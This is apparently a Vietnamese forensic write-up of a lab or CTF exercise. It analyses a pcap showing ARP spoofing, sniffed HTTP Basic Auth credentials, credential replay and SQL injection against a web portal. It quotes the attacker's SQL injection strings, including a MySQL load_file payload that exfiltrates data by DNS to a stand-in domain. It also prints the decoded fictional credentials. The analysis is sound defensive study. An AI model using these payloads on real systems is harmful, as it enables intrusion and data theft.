# WRITEUP BÀI 3: NETWORK FORENSICS (`svl_portal.pcap`)

## 0. Khảo sát tổng quan file PCAP
- Mở file `svl_portal.pcap` bằng **Wireshark**.
- Kiểm tra nhanh qua **Statistics → Capture File Properties** và **Statistics → Protocol Hierarchy**:
  - Tổng cộng **5.448 gói tin** (~3,93 MB), thời gian ghi nhận từ `2023-12-28 19:00:02Z` đến `19:00:14Z` (tức **02:00:02 – 02:00:14 giờ Việt Nam, UTC+7**).
  - Thành phần giao thức: chủ yếu là `TCP/80` (5.412 gói, trong đó có nhiều traffic nền tải gói từ `deb.mirror.example.net`), `UDP/53` (26 gói DNS), `ARP` (10 gói). Không có gói DHCP/NBNS/mDNS/LLMNR.

---

## a. Tìm IP của web server

### Các bước thực hiện
1. Trong Wireshark, dùng bộ lọc hiển thị:
   ```text
   http.host == "portal.svl.local"
   ```
<img width="1919" height="1199" alt="image" src="https://github.com/user-attachments/assets/c0bb1276-b93f-4044-ac68-34c4de4314bf" />

2. Mở thêm **Statistics → Conversations → tab IPv4** để đối chiếu lưu lượng chính.
<img width="1918" height="874" alt="image" src="https://github.com/user-attachments/assets/eb8c4679-0932-4581-bbda-5bacf4b4ee43" />

4. Quan sát cột **Destination** của toàn bộ 140 HTTP request gửi đến `Host: portal.svl.local` (ví dụ gói `4021`, `5231`, `5241`, `5276`), đồng thời xem header phản hồi từ server (ví dụ gói `5233` có `Server: nginx/1.24.0`).
<img width="1244" height="473" alt="image" src="https://github.com/user-attachments/assets/71fe09f6-1b49-4a53-816d-b23d1dd4273f" />

### Kết luận
- IP của web server `portal.svl.local` là **`172.20.0.10`** (MAC `02:42:ac:14:00:0a`, chạy `nginx/1.24.0` trên cổng TCP/80).
- *(Lưu ý: Gói DNS response `5219` trả `portal.svl.local -> 203.0.113.77` chỉ là IP tài liệu giả lập giống các bản ghi DNS khác trong bài, không phải IP thực tế phục vụ HTTP trong mạng nội bộ.)*

---

## b. Tìm username và password của nhân viên đăng nhập khu quản trị; vị trí gửi và định dạng

### Các bước thực hiện
1. Lọc các gói HTTP có chứa thông tin xác thực bằng bộ lọc:
   ```text
   http.authorization
   ```
<img width="1919" height="540" alt="image" src="https://github.com/user-attachments/assets/2b06d386-0cc4-48a8-951c-fa170bf410d3" />

2. Quan sát phiên đăng nhập đầu tiên của nhân viên từ IP `172.20.0.25`:
   - Gói **`5231`**: `GET /admin/` (chưa có header xác thực) → Server trả gói **`5233`**: `401 Unauthorized` kèm `WWW-Authenticate: Basic realm="SVL Admin"`.
   - Gói **`5241`** (`GET /admin/`), **`5251`** (`GET /admin/dashboard.php`), **`5261`** (`GET /admin/payroll.php?month=12`): client gửi kèm header:
     ```http
     Authorization: Basic dGhhby5uZ3V5ZW46VGhAbyMyMDI0IQ==
     ```
<img width="1241" height="437" alt="image" src="https://github.com/user-attachments/assets/0e626da2-ee8c-4c64-bdc1-606778ee8378" />

3. Chuột phải vào gói `5241` → **Follow → HTTP Stream** để xem rõ request/response.
4. Copy chuỗi `dGhhby5uZ3V5ZW46VGhAbyMyMDI0IQ==` đưa vào **CyberChef → From Base64** (hoặc xem trực tiếp mục `Credentials` mà Wireshark tự giải mã trong phần `Authorization` của gói `5241`).

<img width="1919" height="1199" alt="image" src="https://github.com/user-attachments/assets/d8b38b36-69f3-4760-ae32-cb316c2d6301" />


### Kết luận
- **Username:** `thao.nguyen`
- **Password:** `Th@o#2024!`
- **Vị trí gửi & định dạng:** Gửi trong HTTP Request Header **`Authorization: Basic dGhhby5uZ3V5ZW46VGhAbyMyMDI0IQ==`** ở dạng mã hóa **Base64 thuần** (không có mã hóa bảo mật, có thể giải mã ngược ngay lập tức) trên giao thức **HTTP không mã hóa (cổng 80)**.

---

## c. Kẻ tấn công ở bên ngoài hay bên trong mạng?

### Các bước thực hiện
1. Từ kết quả lọc `http.authorization`, nhận thấy ngoài máy `172.20.0.25` (trình duyệt `Firefox/121.0`), còn có máy **`172.20.0.37`** (User-Agent `python-requests/2.31.0`) sử dụng lại đúng header Basic Auth ở **16 gói tin** (`5276` đến `5440`).
2. Kiểm tra lớp Ethernet (Layer 2) và IP (Layer 3) của gói `5276` (và các gói ARP `5268–5272`):
   - Địa chỉ IP nguồn: **`172.20.0.37`** (thuộc dải mạng nội bộ `172.20.0.0/24`, cùng subnet với web server `172.20.0.10`).
   - Địa chỉ MAC nguồn: **`00:0c:29:5f:a3:37`** — giao tiếp trực tiếp với web server, **không đi qua MAC gateway `02:42:ac:14:00:01`**.
   - Giá trị **TTL = 64** (không bị giảm qua router trung gian).
   - Máy này gửi trực tiếp 5 gói **ARP Reply** giả mạo (gói `5268–5272`) tới địa chỉ broadcast `ff:ff:ff:ff:ff:ff` ở tầng Layer 2 — hành động chỉ có thể thực hiện trong cùng broadcast domain nội bộ.

<img width="1919" height="1199" alt="image" src="https://github.com/user-attachments/assets/785a53d4-4ee2-41e5-abd0-8453fb36f0aa" />


### Kết luận
- Kẻ tấn công ở **bên trong mạng LAN nội bộ (`172.20.0.0/24`)**. *(Địa chỉ IP public duy nhất trong pcap là `185.125.190.36` chỉ là traffic nền cập nhật gói `deb.mirror.example.net` của web server `172.20.0.10`.)*

---

## d. Hai điểm yếu bị lợi dụng ở hai giai đoạn

### Các bước thực hiện
1. Lọc toàn bộ lưu lượng HTTP từ IP kẻ tấn công:
   ```text
   ip.src == 172.20.0.37 && http
   ```
2. Đọc lần lượt các URL request mà `172.20.0.37` gửi lên `/admin/report.php`:
   - Gói `5286`: `GET /admin/report.php?q=1` → `200 OK` (`report ok`).
   - Gói `5296`, `5306`: `?q=1'`, `?q=1''` → trả về `400 Bad Request` kèm thông báo **`You have an error in your SQL syntax`** (lộ lỗi SQL).
   - Gói `5316`, `5326`, `5336`: `?q=1' OR '1'='1`, `?q=1' ORDER BY 5-- -`, `?q=1' ORDER BY 6-- -` (dò điều kiện logic và số cột).
   - Gói **`5346`**: `GET /admin/report.php?q=1' UNION SELECT k,v FROM config-- -` → trả về gói **`5348`** (`200 OK`) chứa trực tiếp dữ liệu bảng `config`.
   - Các gói **`5356, 5368, 5380, 5392, 5404, 5416, 5428, 5440`**: dùng `1' UNION SELECT load_file(CONCAT('\\\\s{0..7}.{chunk}.k7x2z.research-example.net\\x')),2-- -` để ép MySQL thực hiện truy vấn DNS ra ngoài (Out-of-Band DNS Exfiltration).

<img width="1919" height="470" alt="image" src="https://github.com/user-attachments/assets/297e5fa6-e820-4742-8c4c-21115b3b0da2" />


### Kết luận
- **(a) Điểm yếu giai đoạn 1 (lấy thông tin đăng nhập):** Khu quản trị `/admin` sử dụng **HTTP Basic Authentication trên giao thức HTTP không mã hóa (chưa có HTTPS/TLS)** nên thông tin đăng nhập chỉ được encode Base64 và truyền dạng rõ trên mạng; đồng thời mạng LAN không có cơ chế chống giả mạo ARP (như Dynamic ARP Inspection).
- **(b) Lỗ hổng giai đoạn 2 (trích xuất dữ liệu CSDL):** Lỗ hổng **SQL Injection** tại tham số **`q`** của trang **`/admin/report.php`** (kẻ tấn công khai thác cả *Error-based*, *In-band UNION-based* và *Out-of-Band DNS* thông qua hàm MySQL `load_file()`).

---

## e. Kẻ tấn công vào được khu quản trị bằng cách nào?

### Các bước thực hiện
1. Dùng bộ lọc `arp` trong Wireshark để xem toàn bộ 10 gói ARP trong file:
   - Gói **`1, 2, 3, 5`** (`19:00:02Z–19:00:06Z`): xác nhận gateway/DNS hợp lệ `172.20.0.1` có MAC thật là **`02:42:ac:14:00:01`**.
   - Gói **`5268, 5269, 5270, 5271, 5272`** (`19:00:09.477Z–19:00:14.277Z`, lặp mỗi 1,2 giây): máy có MAC **`00:0c:29:5f:a3:37`** (chính là `172.20.0.37`) liên tục phát **5 gói Gratuitous ARP Reply giả mạo** (`172.20.0.1 is at 00:0c:29:5f:a3:37`) tới broadcast `ff:ff:ff:ff:ff:ff`.
<img width="1919" height="338" alt="image" src="https://github.com/user-attachments/assets/dfc4c055-94f8-40de-8e7e-f19a2a052c6c" />
2. Đối chiếu header `Authorization` giữa gói `5241` (của `172.20.0.25`) và gói `5276` (của `172.20.0.37`): trùng khớp hoàn toàn chuỗi `Basic dGhhby5uZ3V5ZW46VGhAbyMyMDI0IQ==`.

<img width="1828" height="1038" alt="image" src="https://github.com/user-attachments/assets/e6da154a-eb3a-480c-95a5-634c0fb1974c" />


### Kết luận
- Kẻ tấn công vào khu `/admin` bằng cách **dùng lại (credential replay)** tài khoản của **chị Thu Thảo** (`thao.nguyen` / `Th@o#2024!`).
- Kỹ thuật thu thập thông tin đăng nhập là **ARP Spoofing / MITM (Man-in-the-Middle)** trong mạng LAN kết hợp **nghe lén (sniffing) lưu lượng HTTP Basic Auth dạng plaintext/Base64**.

---

## f. Kẻ tấn công dùng máy chủ (domain) nào để nhận dữ liệu rò rỉ?

### Các bước thực hiện
1. Lọc lưu lượng DNS bằng bộ lọc:
   ```text
   dns
   ```
2. Quan sát 26 gói DNS (13 cặp query/response):
   - 5 domain nền chỉ xuất hiện đúng 1 cặp query/response mỗi tên: `portal.svl.local`, `deb.mirror.example.net`, `time.cloudflare.com`, `update.svl.local`, `mail.svl.local`.
   - **8 cặp query/response bất thường** (gói `5363–5448`) được web server `172.20.0.10` gửi liên tiếp tới DNS server `172.20.0.1:53`, đều có dạng `s<0..7>.<chuỗi_mã_hóa>.k7x2z.research-example.net`.

<img width="1919" height="1199" alt="image" src="https://github.com/user-attachments/assets/26ef9e0b-5666-42a9-b3cd-98b075f10c03" />

### Kết luận
- Domain kẻ tấn công dùng để nhận dữ liệu rò rỉ là: **`k7x2z.research-example.net`**.

---

## g. Kẻ tấn công đã lấy được đầy đủ mật khẩu/khóa bí mật của admin chưa? Giá trị thật và thực nhận?

### Các bước thực hiện
1. **Kiểm tra dữ liệu rò rỉ qua kênh DNS (8 gói `5363–5448`):**
   - Tách 8 subdomain theo thứ tự `s0` → `s7` và kiểm tra mã phản hồi (`rcode`) của từng gói response:
     - `s0` (pkt `5363/5364`, `rcode=0` No error): `knleyx2e`
     - `s1` (pkt `5375/5376`, `rcode=0` No error): `ijpvavz5`
     - `s2` (pkt `5387/5388`, `rcode=0` No error): `kbzdazc7`
     - `s3` (pkt `5399/5400`, **`rcode=2` SERVFAIL, 0 answers**): `hbtdgyjs`
     - `s4` (pkt `5411/5412`, `rcode=0` No error): `mm4wiikt`
     - `s5` (pkt `5423/5424`, `rcode=0` No error): `oy5ucucj`
     - `s6` (pkt `5435/5436`, `rcode=0` No error): `hvvtgoly`
     - `s7` (pkt `5447/5448`, `rcode=0` No error): `li3saiba`

<img width="1919" height="291" alt="image" src="https://github.com/user-attachments/assets/18b91e01-13d6-405e-bf48-2959fb662273" />

   - Giải mã từng mảnh bằng **CyberChef → From Base32** (chữ thường, không padding `=`; mảnh `s7` đệm thêm 3 dấu cách cuối):

     | Mảnh | DNS Query / Response | Subdomain | Giải mã Base32 | Trạng thái DNS |
     |---|---|---|---|---|
     | `s0` | 5363 / 5364 | `knleyx2e` | `SVL_D` | Thành công (`No error`) |
     | `s1` | 5375 / 5376 | `ijpvavz5` | `B_PW=` | Thành công (`No error`) |
     | `s2` | 5387 / 5388 | `kbzdazc7` | `Pr0d_` | Thành công (`No error`) |
     | `s3` | 5399 / 5400 | `hbtdgyjs` | `8f3a2` | **Lỗi `SERVFAIL` (`rcode=2`)** |
     | `s4` | 5411 / 5412 | `mm4wiikt` | `c9d!S` | Thành công (`No error`) |
     | `s5` | 5423 / 5424 | `oy5ucucj` | `v;API` | Thành công (`No error`) |
     | `s6` | 5435 / 5436 | `hvvtgoly` | `=k39x` | Thành công (`No error`) |
     | `s7` | 5447 / 5448 | `li3saiba` | `Z7   ` | Thành công (`No error`) |

<img width="1137" height="680" alt="image" src="https://github.com/user-attachments/assets/e3301efb-a0d0-4518-bd61-28408acd5a7f" />

2. **Đối chiếu với kênh HTTP (in-band SQLi):**
   - Chuột phải gói **`5346`** (`UNION SELECT k,v FROM config-- -`) → **Follow → HTTP Stream** để xem gói phản hồi **`5348`**.
   - Body HTML trả về nguyên văn:
     ```html
     <table><tr><td>db_pw</td><td>SVL_DB_PW=Pr0d_8f3a2c9d!Sv;API=k39xZ7</td></tr></table>
     ```

<img width="1665" height="449" alt="image" src="https://github.com/user-attachments/assets/b887bc41-a537-44d7-8b97-cc6735e27357" />

### Kết luận
- **Giá trị thật đầy đủ:** **`SVL_DB_PW=Pr0d_8f3a2c9d!Sv;API=k39xZ7`** (37 ký tự).
- **Kẻ tấn công đã lấy được đầy đủ chưa & thực nhận gì?**
  - **Nếu chỉ xét kênh DNS:** Web server đã phát đủ 8 mảnh `s0..s7`, nhưng mảnh **`s3`** (`hbtdgyjs` = **`8f3a2`**) bị **`SERVFAIL`** (gói `5400`). Do đó nếu chỉ dựa vào các truy vấn DNS thành công thì kẻ tấn công bị **thiếu 5 ký tự `8f3a2`** (`SVL_DB_PW=Pr0d_[thiếu]c9d!Sv;API=k39xZ7`).
  - **Xét toàn bộ cuộc tấn công:** Kẻ tấn công **ĐÃ lấy được đầy đủ 100%** giá trị **`SVL_DB_PW=Pr0d_8f3a2c9d!Sv;API=k39xZ7`** ngay trước đó qua phản hồi HTTP của đòn **in-band UNION SQL Injection** tại gói **`5348`**.

---

## h. Có nên nghi ngờ chị Thu Thảo không? Cuộc tấn công đến từ thiết bị nào?

### Các bước thực hiện
1. So sánh trực tiếp thông tin định danh giữa máy chị Thu Thảo và máy thực hiện tấn công trong Wireshark:

   | Tiêu chí | Máy chị Thu Thảo (Hợp lệ) | Máy kẻ tấn công |
   |---|---|---|
   | **IP** | `172.20.0.25` | `172.20.0.37` |
   | **MAC Address** | `b4:2e:99:1a:7c:25` *(cùng dải OUI `b4:2e:99` với máy nhân viên `.31` và `.42`)* | `00:0c:29:5f:a3:37` *(OUI `00:0c:29` — **VMware**, khác hẳn máy nội bộ)* |
   | **User-Agent** | `Mozilla/5.0 (... Firefox/121.0)` | `python-requests/2.31.0` *(script tự động)* |
   | **Hành vi** | Duyệt bình thường `/admin/`, `dashboard.php`, `payroll.php` (`5231–5261`) | Phát 5 gói ARP spoof (`5268–5272`) + 16 request SQLi/OOB DNS (`5276–5440`) |

2. Kiểm tra tìm tên máy (hostname) bằng bộ lọc:
   ```text
   dhcp || nbns || mdns || llmnr
   ```
   → Kết quả **0 gói tin**. Trong toàn bộ file `svl_portal.pcap` không có gói tin nào mang thông tin hostname/tên máy.


<img width="1828" height="1038" alt="image" src="https://github.com/user-attachments/assets/cc013013-8d07-4964-931b-e951e84bca5b" />


### Kết luận
- **Không nên nghi ngờ chị Thu Thảo**, vì tài khoản của chị bị đánh cắp và dùng lại từ một thiết bị hoàn toàn khác; máy của chị (`172.20.0.25`) chỉ truy cập nghiệp vụ bình thường bằng trình duyệt Firefox và không thực hiện ARP spoofing hay SQL Injection.
- **Thiết bị thực hiện tấn công:** Máy có IP **`172.20.0.37`**, địa chỉ MAC **`00:0c:29:5f:a3:37`** (card mạng ảo **VMware**), chạy công cụ script **`python-requests/2.31.0`** — khớp với bối cảnh thiết bị/máy ảo của nhà thầu IT cắm vào mạng LAN nội bộ. *(Trong file pcap không chứa các gói DHCP/NBNS/mDNS/LLMNR nên không có chuỗi tên máy/hostname cụ thể.)*
